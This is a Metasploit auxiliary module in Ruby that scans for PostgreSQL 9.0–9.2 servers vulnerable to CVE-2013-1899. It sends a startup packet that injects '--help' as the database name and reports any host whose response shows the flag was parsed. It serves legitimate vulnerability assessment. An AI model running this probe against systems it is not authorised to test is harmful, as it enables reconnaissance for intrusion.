##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::Tcp
  include Msf::Auxiliary::Scanner
  include Msf::Auxiliary::Report

  # Creates an instance of this module.
  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'PostgreSQL Database Name Command Line Flag Injection',
        'Description' => %q{
          This module can identify PostgreSQL 9.0, 9.1, and 9.2 servers that are
          vulnerable to command-line flag injection through CVE-2013-1899. This
          can lead to denial of service, privilege escalation, or even arbitrary
          code execution.
        },
        'Author' => [ 'hdm' ], # Metasploit module
        'License' => MSF_LICENSE,
        'References' => [
          [ 'CVE', '2013-1899' ],
          [ 'URL', 'https://www.postgresql.org/support/security/faq/2013-04-04/' ]
        ],
        'DisclosureDate' => '2013-04-04',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS],
          'Reliability' => []
        }
      )
    )

    register_options([ Opt::RPORT(5432) ])
  end

  def run_host(ip)
    request =
      "\x00\x03\x00\x00" +
      "user\x00" +
      Rex::Text.rand_text_alpha(rand(4) + 4) + "\x00" +
      "database\x00" +
      "--help\x00" +
      "application_name\x00" +
      Rex::Text.rand_text_alpha(rand(4) + 4) + "\x00\x00"

    connect

    probe = [request.length + 4].pack("N") + request

    sock.put(probe)
    resp = sock.get_once(-1, 5)

    if resp.to_s =~ /process_postgres_switches/
      proof = resp[4, resp.length - 4].to_s.gsub("\x00", " ")

      print_good("#{Rex::Socket.to_authority(rhost, rport)} is vulnerable to CVE-2013-1899: #{proof}")
      report_vuln({
        :host	=> rhost,
        :port	=> rport,
        :proto => 'tcp',
        :sname => 'postgres',
        :name	=> self.name,
        :info	=> "Vulnerable: " + proof,
        :refs => self.references
      })
    elsif resp.to_s =~ /pg_hba\.conf/
      print_error("#{Rex::Socket.to_authority(rhost, rport)} does not allow connections from us")
    else
      print_status("#{Rex::Socket.to_authority(rhost, rport)} does not appear to be vulnerable to CVE-2013-1899")
    end
  end
end
